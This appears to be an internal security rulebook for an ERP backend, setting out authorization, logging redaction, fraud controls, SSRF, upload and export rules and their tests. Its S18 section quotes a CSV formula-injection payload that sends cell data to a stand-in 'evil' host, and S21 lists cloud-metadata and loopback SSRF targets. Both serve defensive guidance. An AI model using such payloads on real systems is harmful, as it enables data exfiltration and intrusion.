# Rules S — Security

Implementation patterns (PASETO, `authenticate`, `requirePerm`, permission registry) live in
the `backend-auth` skill. The review procedure lives in `backend-security-review`.
`bun run check:security` (`scripts/check-security-quality.ts`) scans changed backend files for
BSEC001–BSEC005 and requires a security evidence file.

## S01 — Explicit authorization on every route (BSEC001)

```ts
supplierRoute.post(
    "/",
    requirePerm("supplier:create"),          // first middleware after the path
    validate("json", RequestSupplierSchema),
    createHandler,
);
```

- `app.routes.ts` applies `authenticate` (no or invalid Bearer token → 401) and `requireActive`
  (account missing → 401, not `ACTIVE` → 403) to everything under `/api/app`.
- `requirePerm(key)` returns 403 when the token's `perms` lack the key. `is_system: true`
  bypasses it. `requireAnyPerm(...keys)` passes on any one key.
- Every route gates itself. No route relies on a parent router. Sub-routes such as
  `/import/preview`, `/import/status/:id`, `/export`, `/report/csv`, `/sheet/resync-all` are the
  most common misses. BSEC001 fails a route registration without `requirePerm`/`requireAnyPerm`.
- Map: list/detail/summary/export/preview/status → `*:read`; create → `*:create` or `*:write`;
  update → `*:update` or `*:write`; delete → `*:delete`; restore → `*:restore`; sensitive actions
  → their own key (S14). Follow the keys the module already has in the registry.
- `requireSystem` (`src/middleware/system.ts`) limits a route to system positions.
- Public routes live only in `src/modules/auth/` (login, refresh, logout) and `/health`.
  Self-service routes under `modules/application/me/` scope every query to the token's account.
- Exception, **authenticated-only**: a self-service handler under `modules/application/me/` has no
  `requirePerm` (BSEC001 skips that folder). It reads or writes only rows of the token's account
  (S05). Use it for "my profile", "change my password", "my address". Do not use it when a
  permission key fits, or when the handler reaches another account's row.
- Tests for the exception: 401 without a token; own-row scope (another account's id → 404). There
  is no 403 test, because there is no permission.
- Exception, **global lookup read**: the `GET /` list route of a master lookup that holds only
  reference data (names, or the latest exchange rates) has no `requirePerm`. The list is global data that many screens read. The
  routes are in `GLOBAL_LOOKUP_READ_ROUTES` of `scripts/check-security-quality.ts`: `master/unit`,
  `master/size`, `master/fg-category`, `master/rm-category`, and `master/exchange-rate`. `authenticate` and
  `requireActive` still apply. In a listed file, only the `.get("/", ...)` registration is exempt;
  `GET /:id` and every write keep their `requirePerm`. Add a route to the list only with an owner
  decision recorded in a plan.
- Tests for the global lookup read: 401 without a token; 200 for a token without a permission and
  `is_system: false`. There is no 403 test for the list.

## S02 — Activity log on every mutation (R002)

Every POST/PUT/PATCH/DELETE handler calls `logActivity(c, activity, description)` after the
service succeeds and before `sendSuccess`. GET handlers never log. `activity` is
`CREATE | UPDATE | DELETE | CLEAN | LOGIN | LOGOUT`. R002 keeps an exemption list in
`scripts/conventions/r002-log-activity.ts` (`refreshHandler`, enqueue-only and preview
handlers); each entry carries its reason. Documents with history also write a change row
(`purchaseOrderChange`, `qCAuditEvent`) inside the transaction. Pattern: `../audit-log.md`.

## S03 — Logs contain no secrets

Never log tokens, passwords, password hashes, the `Authorization` header, cookies, or API keys.
Log ids, slugs, counts, and outcomes.

`requestLogger` (`src/middleware/request.logger.ts`) logs the query and the JSON body of
POST/PUT/PATCH requests. It prefers the validated body. Without one (failed validation, or no JSON
validator on the route), it re-reads a small JSON body raw (`mayReadRawBody`). `OMIT_BODY` in `src/app.ts` keeps the body of the auth, OIDC, password, and
tracking paths out of the log.

`serializeLogValue` (`src/lib/logger.ts`) keeps each key and replaces the value with
`[REDACTED]` when `isSensitiveKey` matches. `isSensitiveKey` splits the key into words at `_`,
`-`, and a lowercase or digit followed by an uppercase letter. It matches when one word is in
`SENSITIVE_WORDS` (`password`, `token`, `secret`, `key`, `auth`, `authorization`, `cookie`,
`credential`, `hash`, `customer`, `verifier`). A word match, not a prefix match: `author` stays
visible. Nesting deeper than 5 levels is not redacted.

Give a new secret field a name with one of those words, at nesting depth 5 or less. Otherwise
extend `SENSITIVE_WORDS` in the same change (`pin`, `otp`). Put a route whose body holds a
secret outside that reach in `OMIT_BODY`. Never log a body yourself.

## S04 — Secrets come from the environment

Database URL, `PASETO_LOCAL_KEY`, S3 keys, the Google private key, and integration secrets are
read in `src/config/env.ts` (envalid; it fails at start when a required value is missing or
`PASETO_LOCAL_KEY` is not 64 hex characters). They never appear in code, tests, fixtures, or
committed files. `**/.env.*` is gitignored. `apps/api/.env.example` lists the names with empty or
placeholder values. Tests use the fixed test key from CI or `.env.test`.

## S05 — Ownership and scope checks (IDOR)

A permission says "may read imports". It does not say "may read this import". When data belongs
to a user, the service checks it:

```ts
// src/lib/utils/import.cache.ts: the preview cache stores its owner
const cache = await ImportCacheService.get(PREFIX, importId, actorEmail); // null when another user owns it
if (!cache) throw new NotFoundError("Preview tidak ditemukan");             // 404, not 403
```

- Self-service routes (`/api/app/me/*`) take the account id from the token, never from the path.
- An actor cannot manage their own account (`user.service.ts`: "Tidak dapat mengelola akun sendiri").
- Return 404 for an out-of-scope id, so the response does not confirm the id exists.

## S06 — Request size limits

`src/app.ts` sets no global body limit. Each route that reads a large body sets its own:

```ts
bodyLimit({ maxSize: REPORT_MAX_BODY_BYTES, onError: () => { throw new PayloadTooLargeError("Report body exceeds 16 MiB."); } })
```

Auth routes cap the body at 16 KiB (`src/middleware/rate.limit.ts`). File uploads go through
`GetUploadedFile` (`src/lib/get.file.ts`): it checks `Content-Length` and the file size (10 MB)
before it reads the bytes. Never derive a storage key from the user's file name (S19).

## S07 — CORS

`src/app.ts` reflects any origin when `NODE_ENV=development` and allows only `CORS_ORIGINS`
otherwise, with `credentials: true`. Never widen the production branch. `secureHeaders` sets
HSTS, CSP, `X-Frame-Options: DENY`, and `nosniff`; keep them.

## S08 — Supply chain

CI installs with `bun install --frozen-lockfile`. After a dependency change, run `bun run check:audit`
(`bun audit` with the ignores in `dependencies.md` → Audit ignores). Fix or document each advisory in the PR (G15).

## Fraud and integrity (S09–S19)

ERP holds stock, purchase orders, QC decisions, and money values. A staff member or an API client
can try to read or change them. Each rule below closes one class of fraud or error. Every module
README lists its own abuse cases; T11 turns each one into a test.

## S09 — Tenant isolation: not applicable

ERP has no tenant and no organization boundary (`docs/product-context.md`, `AGENTS.md` → Open
decisions). Do not add `tenant_id` and do not claim isolation between organizations. Scope
rules inside one deployment use S05. A design that needs isolation is an open decision first.

## S10 — Server-computed authority and money fields

**Why.** A client sends `"status": "ORDERED"` on a PO draft, a lower `unit_price`, or another
user's email as `created_by`. A server that stores what it receives lets the client approve its
own order at its own price.

**Pattern.** The Request schema carries ids or slugs, quantities, and user text. The service
loads prices and rules from the database and sets the rest:

- `updated_by` / `created_by` = the token's email (`(c.get("user") as RequestUser).email`), passed
  as `actorEmail`.
- Document numbers come from an atomic sequence (`nextStockDocumentNumber` in `src/lib/stock-document-number.ts`, `purchaseDocumentSequence`).
- Status and condition transitions are set by the service ("The server sets GOOD → REJECT, the
  actor, and the status").
- Timestamps come from `@default(now())`/`@updatedAt`; `occurred_on` from the client is checked
  against an allowed window.
- Because `z.object` strips unknown keys, a computed field must not appear in the Request schema.

**Test.** A request with an extra `status` or `created_by` stores the server value. A strict
schema (`.strict()`) returns 422.

## S11 — Idempotency keys for stock, money, and documents

**Why.** The network drops the response of "post adjustment". The browser retries, or the user
clicks twice. Without a key, stock moves twice.

**Pattern** (`src/modules/application/inventory/fg/stock/reject/reject.service.ts`,
`fg/stock/stock.service.ts`):

1. The Request schema has `idempotency_key: z.string().uuid()` (in the body, not a header).
2. Scope = operation + actor: `` `${CREATE_SCOPE}:${actor.id}` ``. Another actor's key is a new request.
3. `request_hash = stockRequestHash({...canonical payload})` (`src/lib/stock-ledger.ts`,
   SHA-256 of the sorted fields).
4. Replay check first: a row with the same scope and key → same hash returns the first result
   with `replayed: true`; another hash throws 409 `IDEMPOTENCY_CONFLICT`.
5. In the transaction, check the replay again, then write the effect. The lock and re-check
   order differs per operation: read the service you copy. The effect row carries
   `idempotency_scope`, `idempotency_key`, and `request_hash`.
   `@@unique([idempotency_scope, idempotency_key])` is the final judge.
6. A concurrent identical request that loses the unique race catches P2002 and returns the
   winner's result (`resolveConcurrent`).

```ts
const replay = await findReplay(prisma, scope, data.idempotency_key, requestHash);
if (replay) return { document: replay, replayed: true };
/* read-only pre-checks (date and period, item, location, balance): a request that cannot post uses no number */
const documentNumber = await nextStockDocumentNumber("RJF");   // own statement, before the transaction
try {
    const outcome = await prisma.$transaction(async (tx) => {
        const concurrent = await findReplay(tx, scope, data.idempotency_key, requestHash);
        if (concurrent) return { replay: concurrent };
        /* effect rows carry idempotency_scope, idempotency_key, request_hash */
    });
} catch (err) {
    return resolveConcurrent(err, scope, data.idempotency_key, requestHash);
}
```

**Test.** T08.

## S12 — Money and quantity invariants

**Why.** A user enters quantity `-5`, so stock goes up on an issue. A float total drifts by a
rupiah per line.

**Pattern.**
- zod: `z.number().positive()` for quantities and amounts unless zero is valid.
- Prisma `Decimal @db.Decimal(p, s)`; arithmetic with `Prisma.Decimal` methods, never `number` (D07).
- Named `CHECK` constraints in the migration (`fg_stocks_qty_nonnegative_check`), mapped to a
  business error.
- Balance changes through `postStockEntries`, which refuses a negative result.

**Test.** Quantity 0 or negative → 422; an issue above the balance → 400 and the balance
unchanged; a direct SQL write that breaks a `CHECK` fails.

## S13 — Posted records are immutable

**Why.** After a period closes, a staff member edits a stock movement to hide a missing unit, or
deletes a reject document.

**Pattern.** Stock movements, condition documents, receipts, approvals, and QC events have no
update or delete path. A correction is a new row:
- `StockConditionDocument.reversal_of_id @unique` (one reversal per document) and status `REVERSED`;
- `StockMovement.correction_of_id` for movement corrections;
- `purchaseReceiptQuantityCorrection` with `reversal_of_id` for receipt corrections.
Period rules: forecast and stock postings check the allowed period (`forecast.period-lock.shared.ts`,
the stock adjustment window of six months back).

**Test.** No update or delete function exists for posted tables (review). A reversal restores the
balance; a second reversal → 409; a posting outside the period window → 400.

## S14 — Separation of duties

**Why.** A user approves their own handover. A role manager grants themselves "approve PO".

**Pattern.**
- One permission key per sensitive action (`qc:handover:approve-qc`, `qc:handover:approve-rm`,
  `inventory:fg-stock:reverse-reject`, `system:account:assign`), never a generic `write`.
- A required `reason` on reversals, corrections, and cancellations.
- The service blocks self-decisions: `if (actor.id === handover.created_by_id) throw approvalActorInvalid(...)`.
- RBAC delegation (`src/lib/rbac/role-assignment.ts` → `assertRoleAssignable`): no change to the
  actor's own account; protected roles (developer, system positions) stay under system-actor
  control; an actor cannot assign a role whose permissions they do not hold (`missingPermissions`).
  The actor's access is read from the database in the same transaction, never from token claims.
- The change row holds `before` and `after` (`purchaseOrderChange`).

**Test.** The rule: the creator decides their own document → 403 (H05). The QC handover
approval answers 400 `QC_APPROVAL_ACTOR_INVALID` today (`approvalActorInvalid` in `qc.shared.ts`).
That is its current contract. Change it to 403 only in an approved change to that approval contract. An actor
without a key assigns a role that has it → 403. The change row has `before`, `after`, and `reason`.

## S15 — Rate limits and lockout

**Why.** An attacker guesses passwords, or a script floods an expensive endpoint.

**Pattern** (`src/middleware/rate.limit.ts`, Redis sliding window):
- A global limiter in `src/app.ts`: per account (from a valid access token) or per IP; temporary
  block in production. It is off when `NODE_ENV=test`.
- Login: attempts per email + IP and per IP in a 15-minute window (`auth.service.ts`,
  `TooManyRequestsError`).
- Refresh: its own limiter keyed by the refresh token's account.
- Integration API: per client (`integration.routes.ts`, `INTEGRATION_RATE_LIMIT_PER_MIN`).
- The client IP comes from `getConnInfo`, not from `X-Forwarded-For`.
- Login gives the same response for an unknown account and a wrong password.

**Test.** N + 1 attempts → 429. Unknown account and wrong password give equal bodies.

## S16 — Verified external callbacks

ERP has no inbound webhook today. Integration clients call `/api/integration/v1` with an API key
(`authenticateIntegration`, `requireScope`). The first webhook needs: HMAC over the raw body with
a constant-time compare (`crypto.timingSafeEqual`), a timestamp window of 5 minutes or less, a
unique provider event id (replay → 200, no effect), and a re-read from the provider before any
state change. Design it with the user first.

## S17 — Audit records that cannot change

**Why.** The activity log (`logging_activities`) is operational. Users with `activity_log:clean`
can prune it, and a repeatable job wipes it on 1 January and 1 July (`src/queues/activity-log.processor.ts`).
It does not prove who changed a posted record.

**Pattern.** Durable history lives in domain tables written in the same transaction as the change:
`purchase_order_changes`, `rm_work_order_changes`, `qc_audit_events`, reversal and correction rows.
- MUST NOT add an update or delete path to these tables.
- Redact before you write `before`/`after`: no passwords, tokens, or file contents (S03).

## S18 — Exports

**Why.** A staff member exports the full supplier list before leaving. Or a supplier name
`=HYPERLINK("http://evil/?"&A1,"Klik")` runs as a formula when someone opens the CSV.

**Pattern.**
- Permission: the module's `*:read` key, or a dedicated `*:export` key when the module has one
  (`inventory:fg-issuance:export`).
- Cap: `REPORT_MAX_ROWS = 50_000` (`@erp/shared/report/report.schema`), checked with `count()`
  before rendering (`assertReportSize`, `src/lib/table-report.ts`) → 400 with a filter hint.
- Escaping: cells that start with `=`, `+`, `-`, `@`, tab, or CR get a `'` prefix
  (`reportCsv` in `supplier.service.ts`). Known gap: the ExcelJS `exportCsv` path does not escape;
  fix it when you touch an export.
- Report exports write `logActivity(c, "CREATE", "Report <module>: csv, scope=…")`.
- Details: the `export-csv` skill.

## S19 — Uploads

**Why.** A user uploads an HTML file named `scan.png`. The server serves it inline and the script
steals a session.

**Pattern.**
- CSV import: `GetUploadedFile(c)` checks multipart, size (10 MB), and a MIME allowlist before
  reading.
- Documents and images: `assertDocumentFile(buf, declaredMime, size)` (`src/lib/document-file.ts`)
  checks 50 MiB and the magic bytes (PDF, PNG, JPEG, WebP); the declared MIME must match.
- Storage key: `generateKey(module, entityId, ext)` (`src/lib/s3.ts`) → `<module>/<entityId>/<uuid>.<ext>`.
  Never the user's file name.
- Download: `presignUrl(key, ttl, { contentDisposition })`; never serve user content inline from the API domain.

**Test.** HTML bytes with a `.png` type → 400 `DOCUMENT_FILE_INVALID`; a file over the limit →
413; the stored key never contains the original name.

## Identity, outbound calls, cost, surface (S20–S26)

These rules cover the OWASP API Security Top 10 (2023) items that S01–S19 do not. Each rule
states the target. Where ERP does not meet the target today, the rule names the gap. A change
that touches the gap fixes it or records it in the review.

## S20 — One identity per route group

**Why.** An integration client that calls an application route, or a user token that works on
the integration API, merges two identities. A route that reads a `role` from the body lets a
user call functions they do not hold (OWASP API5).

**Pattern.** Each group has one credential and one middleware:
- `/api/app/*`: `authenticate` (`src/middleware/auth.ts`) accepts only a PASETO access token.
  `decryptAccess` rejects any token whose `type` is not `"access"` (`src/lib/paseto.ts`), so a
  refresh token or an integration key is 401.
- `/api/integration/v1/*`: `authenticateIntegration` (`src/middleware/integration-auth.ts`)
  accepts only an `erp_<prefix>_<secret>` key (`src/lib/integration-key.ts`). A user token
  does not match the key pattern, so it is 401 `INTEGRATION_UNAUTHORIZED`.
- `/api/auth/refresh`: only a refresh token (`decryptRefresh`, `type: "refresh"`).
- The actor, role, permissions, and `is_system` come from the verified credential. Never from a
  path, a header, or a body field (S10).

**Test.** A user access token on an integration route → 401 (`src/test/integration/integration-auth.test.ts`).
An integration key on one `/api/app/*` route → 401. A refresh token as the Bearer token on one
`/api/app/*` route → 401. Gap: no route test covers the last two today (`paseto.test.ts` covers the
`type` check only at unit level). Add both when a change touches `authenticate` or adds a route group.

## S21 — No server-side request to a user-supplied URL (SSRF)

**Why.** A setting or a job payload holds `http://169.254.169.254/` or an internal host. The API
or the worker fetches it and leaks cloud credentials or internal data (OWASP API7).

**Current state.** ERP fetches fixed or deployment-configured hosts, plus one per-client URL:
- BI exchange rates: a constant base URL; only the currency and dates go into the query string
  (`buildRateUrl` in `src/modules/application/master/exchange-rate/exchange-rate.worker.ts`).
- Google Sheets: the `googleapis` client; the spreadsheet id and tab name come from `env.ts`
  (`src/modules/application/suppliers/sheet/sheet.service.ts`), never from a request.
- S3: Bun `S3Client` with the bucket and endpoint from `env.ts` (`src/lib/s3.ts`).
  `presignUrl` signs a key that the server generated (`generateKey`, S19).
- OIDC back-channel logout: `deliverBackchannelLogout` (`src/modules/oidc/queue/sso-session.service.ts`)
  posts to the client's `sso_backchannel_logout_uri`. `isDeliverableUrl` and `checkDeliveryHost`
  check the scheme, resolve the host, and refuse private addresses. `OIDC_BACKCHANNEL_ALLOWED_HOSTS`
  allows named private hosts. Outside production, `isDeliverableUrl` also accepts `http` on `localhost`.
It pins the checked address, sets a timeout, and never follows a redirect.

**Pattern** for a new user or setting URL: allow only `https` and a host allowlist. Resolve the
host, then reject private, loopback, link-local, and metadata ranges on the resolved address
(`checkDeliveryHost` shows this step). Disable redirects, or check each hop again. Set a timeout (C04) and a
response size cap. Design it with the user first.

**Test.** `http://127.0.0.1`, `http://169.254.169.254`, a host that resolves to `10.0.0.1`, and a
redirect to an internal host are each rejected.

## S22 — Bounded cost per request (resource consumption)

**Why.** One slow query, one huge array in a body, or one unindexed `contains` search on a large
table holds pool connections. Then every user waits (OWASP API4).

**Pattern (target).**
- Database: `statement_timeout` and `idle_in_transaction_session_timeout` on every API and
  worker connection, and a pool `connectionTimeoutMillis`. A job that needs longer sets
  `SET LOCAL statement_timeout` inside its transaction.
- Request: the Hono `timeout(60000)` in `src/app.ts` stays on (504 after 60 s).
- Lists: `take` has a hard maximum in the shared Query schema (D10). `GetPagination`
  (`src/lib/utils/pagination.ts`) does not cap `take`; the schema must.
- Bodies: `bodyLimit` on routes that read a large body (S06); auth routes cap at 16 KiB.
- Request schemas: every array and string in `@erp/shared` has `.max()`.
- Search: free-text search on a large table uses a `gin_trgm_ops` index
  (`raw_materials_name_trgm_idx`, `prisma/schema.prisma`) or a prefix match.
- `sanitizer` (`src/middleware/sanitizer.ts`) rejects a query value over 2,000 characters.

**Gaps today.**
- `src/config/prisma.ts` builds the `pg` pool with only `connectionString`: no
  `statement_timeout`, no `idle_in_transaction_session_timeout`, no `connectionTimeoutMillis`.
  The API and the worker share this file. A slow query runs until it ends.
- The 60 s Hono timeout returns 504 but does not cancel the query. Some request-path interactive
  transactions set `timeout: 120_000` (`exportCsv`, `forecast.service.ts`), longer than the request.
- Not every shared `z.array` has `.max()`. Check each array in the change.

Review flags a new unbounded query, array, or string. Fixing the pool gap is a separate task
that needs the user's decision.

**Test.** A body with an array over the cap → 422 from `validate`. A body over a route
`bodyLimit` → 413. A list with `take` over the maximum → 422. A query value over 2,000
characters → 400 `INVALID_INPUT`.

## S23 — Third-party responses are untrusted

**Why.** The BI service returns an unexpected shape, a huge body, or a wrong rate. Trusting it
stores a wrong exchange rate that later prices purchase orders (OWASP API10).

**Pattern.** Parse the response into a known shape and validate it. Set a timeout (C04) and cap
the body size. Re-check a value that changes money or status before you store it.

**Current state.** `parseLatestSellRate` checks the XML shape and keeps only finite, positive
rates. The fetch has `AbortSignal.timeout` (C04) and a body cap (`BI_MAX_RESPONSE_BYTES`). Gap: no
range check against the last stored rate. `readRange` (`src/lib/google-sheets.ts`) casts the sheet values to `string[][]` without a
check. Validate each sheet row with a schema before it changes a record.

## S24 — Known deployed surface

**Why.** A debug route, an open documentation route, or a job board in production gives an
attacker a map or a control panel (OWASP API9).

**Pattern.**
- Public routes are only `/health` (`src/app.ts`), the routes in `src/modules/auth/`, and the
  OIDC provider under `/api/oidc` (`src/modules/oidc/oidc.routes.ts`, ADR 0006). Discovery and
  JWKS are public by design. The token endpoint checks the client credentials. The logout
  endpoint checks the signed `id_token_hint`. Every other route sits under `authenticate` or
  `authenticateIntegration`.
- The API serves no documentation, debug, or job-board route. The integration OpenAPI document is
  a committed file (`docs/integration/openapi.v1.json`, written by
  `bun run --cwd apps/api integration:openapi`), not a route. The Postman collection is a file
  (`apps/api/docs/postman/erp-flamboyan.postman_collection.json`).
- Every integration route appears in the OpenAPI document. A new route in
  `integration.routes.ts` updates the generator in the same change.

**Test.** `src/test/integration/openapi.test.ts` checks that the committed document matches the
generator and lists the catalog and outlet stock operations. Gap: no test compares the
registered integration routes with the document. Review checks it by hand.

## S25 — Credential storage

**Why.** A leaked table of plain or fast-hashed passwords gives the attacker every account. A
session that survives a password change keeps a thief logged in (OWASP API2).

**Pattern.**
- Passwords: `hashPassword` uses argon2id through `Bun.password` (`src/lib/password.ts`).
  Login verifies a dummy hash for an unknown account, so timing does not reveal it
  (`login` in `auth.service.ts`).
- Integration keys: only the SHA-256 hash of a 256-bit random secret is stored
  (`src/lib/integration-key.ts`). The lookup is by hash; revoked and expired keys fail.
- Refresh tokens: PASETO v3.local; the `refresh_tokens` row holds the `jti`, family, and expiry.
  Each refresh rotates the row in one transaction; a reused token revokes the family
  (`auth.service.ts`).
- Revocation: a password reset (`user.service.ts`), a password change
  (`me.service.ts`), and a role change (`account.service.ts`) revoke the account's refresh
  tokens.
- Never compare a password, token, or key with `===` on the secret.

**Revocation of access tokens (ADR 0010).** Postgres is the only authority; no Redis entry exists.
Each revocation site calls `stampAccountRevocation` (`src/lib/account-session-lock.ts`) in its own
transaction. It writes `accounts.sessions_revoked_at` from the Postgres clock. `authenticate`
(`src/middleware/auth.ts`) reads that time and the token family in one statement on every request.
A token with `iat` at or before that time, or of a dead family, gets 401. `requireActive`
(`src/middleware/active.ts`) blocks a suspended account on every request.

**Known limit.** A Role (Jabatan) permission edit ends SSO sessions but revokes no ERP access
token. The token keeps the permissions it was issued with until `ACCESS_TOKEN_TTL_SEC` (default
900 s). A change that needs instant permission loss is an open decision.

**Test.** After a password change, the old refresh token → 401. A reused refresh token revokes
its family. A revoked integration key → 401.

## S26 — No injection into logs, headers, or redirects

**Why.** A name with a newline forges a log line. A CR or LF in a header value splits the
response. A user-controlled redirect sends a user to a phishing page.

**Pattern.**
- Put user values in winston metadata (`logger.info("Supplier created", { slug })`), never in
  the message string. Production uses `winston.format.json()` (`src/lib/logger.ts`), which
  escapes control characters in every field. The development format prints the message as is.
- `requestLogger` (`src/middleware/request.logger.ts`) puts only the method, path, status,
  and duration in the message; the query and body go to metadata and pass the redaction.
- Header values come from code constants or validated values. `Content-Disposition` file names
  are built from fixed text, `Date.now()`, or validated numbers (`csvResponse` callers), or are
  encoded with `encodeURIComponent` (`getAttachmentDownload` in `reject.service.ts`). Never put raw user text in a header.
- The only API redirect is the OIDC logout 302 (`logout.controller.ts`). `redirectTarget` in
  `logout.service.ts` accepts a `post_logout_redirect_uri` only on the origin of the client's
  `sso_launch_url`. When it returns `null`, `endSessionByHint` uses `loginUrl()`. A new redirect goes only to a fixed
  path or an allowlisted origin. The web app checks `next` itself (FS04).
- `requestId` (`src/middleware/request.ts`) echoes a client `x-request-id` without a format
  check. Treat the request id in logs as client data, not as proof.

**Test.** A body field `"A\nINFO forged"` produces one JSON log line in the production format.

## Other checks for the security review

- Workers validate `job.data` with the payload schema before use (BSEC005, J06).
- Job payloads carry no secrets or tokens (J04).
- Redis keys are built from validated ids, never raw input; the import cache key holds the owner.
- Password hashing and credential storage: S25. Rate limits for credential endpoints: S15.
- Outbound calls and third-party data: S21, S23, C04.
- Google Sheets writes use `valueInputOption: "USER_ENTERED"`, so a cell value that starts with
  `=` becomes a formula in the sheet. Escape user text before a sheet write (S18).
